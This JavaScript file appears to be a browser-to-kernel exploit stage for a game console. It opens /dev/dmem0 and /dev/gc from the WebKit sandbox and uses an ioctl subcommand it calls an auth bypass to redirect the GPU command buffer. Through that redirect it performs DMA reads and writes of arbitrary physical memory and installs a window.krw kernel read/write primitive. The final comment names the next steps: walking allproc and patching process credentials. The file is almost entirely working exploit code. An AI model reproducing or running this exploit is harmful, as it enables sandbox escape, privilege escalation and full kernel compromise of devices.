// C-GCIB kernel stage — pure-syscall lane for the WebKit context.
// No libSceGnmDriver (not loaded in the browser): GPU work is submitted by
// redirecting the GC indirect buffer via /dev/gc ioctl 0xC0848119 subcmd
// 0x10001 (auth bypass, live-confirmed 13.60). GPU fetch is triggered by the
// system compositor rendering between frames (escalate_v2 pattern).
//
// Stages:
//   0 gates      open /dev/dmem0 + /dev/gc from webkit sandbox, log errno
//   1 setup      dmem alloc (cmd page + target + ioring), mmap RW
//   2 write PoC  PM4 NOP sled + WRITE_DATA magics -> target PA, arm IB, poll
//   3 read PoC   DMA_DATA physical read -> ioring, verify, log sample
//   4 krw        expose window.krw {read, write, scan} in browser console
//
// Tunables: window.GCIB_CFG = { wrRawPa: true, dmaDirRead: 0x50000000, ... }

import { int64 } from "./utils/int64.js";

const DMEM_ALLOC = 0xC0288001;
const GC_IOCTL   = 0xC0848119;
const SUBCMD_BYPASS = 0x10001;
const PAGE = 0x4000;
const O_RDWR = 2;
const PROT_RW = 3;
const MAP_SHARED = 1;
const GARLIC = 3;

const PM4_HDR = (op, n) => (0xC0000000 | (op << 16) | (n & 0x3FFF)) >>> 0;
const NOP     = () => PM4_HDR(0x10, 0);
const WRITE1  = () => PM4_HDR(0x37, 3);
const DMADATA = () => PM4_HDR(0x41, 7);
const WR_CTRL = ((5 << 8) | (1 << 16)) >>> 0;

const MAGIC = [0xC0FFEE42, 0xDEADBEEF, 0x41545244, 0xBADC0DE5];

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function cfg() {
  const c = window.GCIB_CFG || {};
  return {
    wrRawPa: c.wrRawPa ?? true,          // WRITE_DATA dst = raw PA (else GPUVA)
    dmaDirRead: c.dmaDirRead ?? 0x50000000,
    dmaBytesDwords: c.dmaBytesDwords ?? false, // dword6 = bytes<<2 vs bytes
    pollMs: c.pollMs ?? 30000,
    scanLo: c.scanLo ?? 0x0,
    scanHi: c.scanHi ?? 0x40000000,
    scanStep: c.scanStep ?? 0x200000,
  };
}

export async function runKernelExploit(p, chain, log) {
  const say = (m, t) => log("[gcib] " + m, t || "log");
  const C = cfg();

  const sys = async (nr, ...a) => (await chain.syscall(nr, ...a)).low | 0;
  const hex = (v) => "0x" + (v.low !== undefined
    ? ((v.hi >>> 0).toString(16).padStart(8, "0") + (v.low >>> 0).toString(16).padStart(8, "0"))
    : v.toString(16));

  // ---------- Stage 0: gates ----------
  say("stage0: opening devices");
  const dmfd = await sys(SYS_OPEN, p.stringify("/dev/dmem0"), O_RDWR, 0);
  say("/dev/dmem0 fd=" + dmfd + (dmfd < 0 ? " errno=" + (-dmfd) : ""), dmfd < 0 ? "error" : "info");
  if (dmfd < 0) throw new Error("dmem0 unreachable from webkit");

  const gfd = await sys(SYS_OPEN, p.stringify("/dev/gc"), O_RDWR, 0);
  say("/dev/gc fd=" + gfd + (gfd < 0 ? " errno=" + (-gfd) : ""), gfd < 0 ? "error" : "info");
  if (gfd < 0) throw new Error("gc unreachable from webkit");

  // ---------- Stage 1: dmem + mappings ----------
  const allocDmem = async () => {
    const req = p.malloc(0x40, 1);
    for (let i = 0; i < 0x40; i += 8) p.write8(req.add32(i), new int64(0, 0));
    p.write8(req.add32(0x00), new int64(0, 0));          // start
    p.write8(req.add32(0x08), new int64(0x80000000, 1)); // end 0x180000000 (6GB)
    p.write8(req.add32(0x10), new int64(PAGE, 0));       // len
    p.write8(req.add32(0x18), new int64(PAGE, 0));       // align
    p.write4(req.add32(0x20), GARLIC);
    const r = await sys(SYS_IOCTL, dmfd, DMEM_ALLOC, req);
    if (r < 0) return new int64(0xffffffff, 0xffffffff);
    return p.read8(req);
  };

  say("stage1: dmem allocs");
  const paCmd = await allocDmem();
  const paTgt = await allocDmem();
  const paIo  = await allocDmem();
  say("paCmd=" + hex(paCmd) + " paTgt=" + hex(paTgt) + " paIo=" + hex(paIo));
  if (paCmd.hi === 0xffffffff && paCmd.low === 0xffffffff)
    throw new Error("dmem alloc failed");

  const u32le = (s, off) => {
    let v = 0;
    for (let i = 0; i < 4 && off + i < s.length; i++)
      v |= s.charCodeAt(off + i) << (i * 8);
    return v >>> 0;
  };
  const findDynsym = (names) => {
    const base = p.libKernelBase;
    const phoff = p.read8(base.add32(0x20)).low;
    const phentsize = p.read2(base.add32(0x36));
    const phnum = p.read2(base.add32(0x38));
    let dynOff = 0;
    for (let i = 0; i < phnum; i++) {
      const ph = base.add32(phoff + i * phentsize);
      if (p.read4(ph) === 2) { dynOff = p.read8(ph.add32(0x10)).low; break; }
    }
    if (!dynOff) return {};
    const toPtr = (v) => (v.hi === 0 && v.low < 0x10000000) ? base.add32(v.low) : v;
    let strtab = null, symtab = null, hash = null, gnuHash = null;
    for (let j = 0; j < 4096; j++) {
      const ent = base.add32(dynOff + j * 16);
      const tag = p.read8(ent);
      if (tag.hi === 0 && tag.low === 0) break;
      const val = p.read8(ent.add32(8));
      if (tag.hi === 0) {
        if (tag.low === 5) strtab = toPtr(val);
        else if (tag.low === 6) symtab = toPtr(val);
        else if (tag.low === 4) hash = toPtr(val);
        else if (tag.low === 0x6ffffef5) gnuHash = toPtr(val);
      }
    }
    if (!strtab || !symtab) return {};
    let nchain = 0;
    if (hash) {
      nchain = p.read4(hash.add32(4)) >>> 0;
    } else if (gnuHash) {
      const nbuckets = p.read4(gnuHash) >>> 0;
      const symoffset = p.read4(gnuHash.add32(4)) >>> 0;
      const bloomSize = p.read4(gnuHash.add32(8)) >>> 0;
      const buckets = gnuHash.add32(16 + bloomSize * 8);
      let maxIdx = 0;
      for (let b = 0; b < nbuckets; b++) {
        let idx = p.read4(buckets.add32(b * 4)) >>> 0;
        if (idx === 0) continue;
        for (;;) {
          const val = p.read4(buckets.add32(nbuckets * 4 + (idx - symoffset) * 4)) >>> 0;
          if (idx > maxIdx) maxIdx = idx;
          idx++;
          if (val & 1) break;
        }
      }
      nchain = maxIdx + 1;
    }
    const want = {};
    for (const n of names) want[n] = { p4: u32le(n, 0), found: null };
    const maxScan = Math.min(nchain, 200000);
    for (let i = 0; i < maxScan; i++) {
      let allDone = true;
      for (const n of names) if (!want[n].found) { allDone = false; break; }
      if (allDone) break;
      const sym = symtab.add32(i * 24);
      const namePtr = strtab.add32(p.read4(sym) >>> 0);
      const first4 = p.read4(namePtr) >>> 0;
      for (const n of names) {
        const w = want[n];
        if (w.found || first4 !== w.p4) continue;
        let ok = true;
        for (let k = 0; k < n.length; k++) {
          if (p.read1(namePtr.add32(k)) !== n.charCodeAt(k)) { ok = false; break; }
        }
        if (ok && p.read1(namePtr.add32(n.length)) === 0) {
          w.found = toPtr(p.read8(sym.add32(8)));
        }
      }
    }
    const out = {};
    for (const n of names) out[n] = want[n].found;
    return out;
  };

  say("resolving libkernel symbols (ELF dynsym)...");
  const syms = findDynsym(["sceKernelMapDirectMemory", "__error"]);
  say("MapDirectMemory=" + (syms.sceKernelMapDirectMemory ? hex(syms.sceKernelMapDirectMemory) : "null") +
      " __error=" + (syms.__error ? hex(syms.__error) : "null"));
  const getErrno = async () => {
    if (!syms.__error) return -1;
    const ep = await chain.call(syms.__error);
    return p.read4(ep) >>> 0;
  };
  const isBadVa = (va) => !va || (va.hi >>> 0) >= 0x8000 ||
    (va.hi === 0 && (va.low >>> 0) < 0x10000);

  const mapDmem = async (pa, label) => {
    if (syms.sceKernelMapDirectMemory) {
      const outBuf = p.malloc(0x10, 1);
      p.write8(outBuf, new int64(0, 0));
      const rc = await chain.call(syms.sceKernelMapDirectMemory, outBuf, PAGE, 0x33, 0, pa, PAGE);
      const va = p.read8(outBuf);
      say(label + " MapDirectMemory rc=" + hex(rc) + " va=" + hex(va));
      if ((rc.low >>> 0) === 0 && (rc.hi >>> 0) === 0 && !isBadVa(va)) return va;
    }
    for (const prot of [0x33, PROT_RW]) {
      const va = await chain.syscall(SYS_MMAP, 0, PAGE, prot, MAP_SHARED, dmfd, pa);
      say(label + " raw mmap prot=0x" + prot.toString(16) + " va=" + hex(va) + " errno=" + (await getErrno()));
      if (!isBadVa(va)) return va;
    }
    return new int64(0xffffffff, 0xffffffff);
  };
  const vaCmd = await mapDmem(paCmd, "cmd");
  const vaTgt = await mapDmem(paTgt, "tgt");
  const vaIo  = await mapDmem(paIo, "io");
  say("vaCmd=" + hex(vaCmd) + " vaTgt=" + hex(vaTgt) + " vaIo=" + hex(vaIo));
  if (isBadVa(vaCmd) || isBadVa(vaTgt) || isBadVa(vaIo))
    throw new Error("mmap failed");

  // preset target with a marker so we can detect the write
  for (let i = 0; i < 16; i++) p.write4(vaTgt.add32(i * 4), 0xAAAAAAAA);

  // ---------- helpers ----------
  const paNum = (pa) => pa.low >>> 0;
  const toI64 = (pa) => pa instanceof int64
    ? pa
    : new int64(pa >>> 0, Math.floor(pa / 0x100000000) >>> 0);

  const buildWriteBuf = () => {
    const d = [];
    for (let i = 0; i < 2048; i++) d.push(NOP());
    for (let i = 0; i < 4; i++) {
      const dst = paTgt.add32(i * 4);
      d.push(WRITE1(), WR_CTRL, dst.low >>> 0, dst.hi >>> 0, MAGIC[i]);
    }
    for (let i = 0; i < 2048; i++) d.push(NOP());
    return d;
  };

  const buildReadBuf = (srcPa, nBytes) => {
    const s = toI64(srcPa);
    const d = [];
    for (let i = 0; i < 2048; i++) d.push(NOP());
    d.push(DMADATA(), C.dmaDirRead >>> 0, s.low >>> 0, s.hi >>> 0, paIo.low >>> 0, paIo.hi >>> 0,
           (C.dmaBytesDwords ? nBytes << 2 : nBytes) >>> 0);
    for (let i = 0; i < 2048; i++) d.push(NOP());
    return d;
  };

  const armIB = async (nDwords) => {
    const buf = p.malloc(0x100, 1);
    for (let i = 0; i < 0x100; i += 4) p.write4(buf.add32(i), 0);
    p.write4(buf.add32(0), SUBCMD_BYPASS);
    p.write4(buf.add32(4), paNum(paCmd));     // IB base (low32 PA)
    p.write4(buf.add32(8), nDwords);          // IB size dwords
    p.write4(buf.add32(12), 0);               // flags=0 -> skip validation
    const r = await sys(SYS_IOCTL, gfd, GC_IOCTL, buf);
    return r;
  };

  const loadBuf = (dwords) => {
    for (let i = 0; i < dwords.length && i < PAGE / 4; i++)
      p.write4(vaCmd.add32(i * 4), dwords[i] >>> 0);
  };

  const resetIB = async () => {
    const buf = p.malloc(0x100, 1);
    for (let i = 0; i < 0x100; i += 4) p.write4(buf.add32(i), 0);
    p.write4(buf.add32(0), SUBCMD_BYPASS);
    p.write4(buf.add32(4), 0);
    p.write4(buf.add32(8), 0);
    p.write4(buf.add32(12), 0);
    await sys(SYS_IOCTL, gfd, GC_IOCTL, buf);
  };

  // ---------- Stage 2: DMA write test ----------
  say("stage2: arming IB with WRITE_DATA magic test");
  const wb = buildWriteBuf();
  loadBuf(wb);
  const armR = await armIB(wb.length);
  say("IB arm ret=" + armR + " dwords=" + wb.length, armR === 0 ? "info" : "error");
  if (armR !== 0) throw new Error("IB redirect ioctl failed");

  say("polling target for GPU fetch (compositor-driven)...");
  let hits = 0;
  const t0 = Date.now();
  while (Date.now() - t0 < C.pollMs) {
    const v0 = p.read4(vaTgt) >>> 0;
    if (v0 === MAGIC[0]) { hits++; break; }
    await sleep(100);
  }
  const got = [];
  for (let i = 0; i < 4; i++) got.push(p.read4(vaTgt.add32(i * 4)) >>> 0);
  say("target[0..3]=" + got.map((x) => x.toString(16)));
  if (got[0] === MAGIC[0] && got[1] === MAGIC[1] && got[2] === MAGIC[2] && got[3] === MAGIC[3]) {
    say("*** GPU DMA WRITE CONFIRMED FROM WEBKIT ***", "success");
  } else {
    say("no write yet — compositor may not be fetching; tune GCIB_CFG / retry", "error");
  }

  // ---------- Stage 3: DMA read ----------
  say("stage3: DMA_DATA physical read test");
  const krw = {
    read: async (pa, dwords) => {
      for (let i = 0; i < PAGE / 4; i++) p.write4(vaIo.add32(i * 4), 0xDEADDEAD);
      const rb = buildReadBuf(pa, Math.min(dwords, PAGE / 4) * 4);
      loadBuf(rb);
      await armIB(rb.length);
      const t1 = Date.now();
      while (Date.now() - t1 < C.pollMs) {
        const v = p.read4(vaIo) >>> 0;
        if (v !== 0xDEADDEAD) break;
        await sleep(100);
      }
      const out = new Uint32Array(dwords);
      for (let i = 0; i < dwords; i++) out[i] = p.read4(vaIo.add32(i * 4)) >>> 0;
      return out;
    },
    write: async (pa, values) => {
      const basePa = toI64(pa);
      const d = [];
      for (let i = 0; i < 2048; i++) d.push(NOP());
      for (let i = 0; i < values.length; i++) {
        const dst = basePa.add32(i * 4);
        d.push(WRITE1(), WR_CTRL, dst.low >>> 0, dst.hi >>> 0, values[i] >>> 0);
      }
      for (let i = 0; i < 2048; i++) d.push(NOP());
      loadBuf(d);
      await armIB(d.length);
      await sleep(500);
    },
    scan: async (lo, hi, step) => {
      step = step || C.scanStep;
      for (let pa = lo; pa < hi; pa += step) {
        const page = await krw.read(pa, 4);
        if (page[0] === 0x464c457f) {
          say("ELF magic at PA " + pa.toString(16), "success");
          return pa;
        }
        if ((pa & 0x3fffff) === 0) say("scan @" + pa.toString(16));
      }
      return 0;
    },
  };
  window.krw = krw;
  say("window.krw installed (read/write/scan)", "info");

  const test = await krw.read(paTgt, 4); // read back our own dmem target
  say("self-read test: " + test.map((x) => x.toString(16)));

  await resetIB();
  say("done. Next: S scan -> walk allproc -> P cred patch (offsets in SESSION_STATE pass 8)");
  return { done: true, dmaWrite: hits > 0 };
}
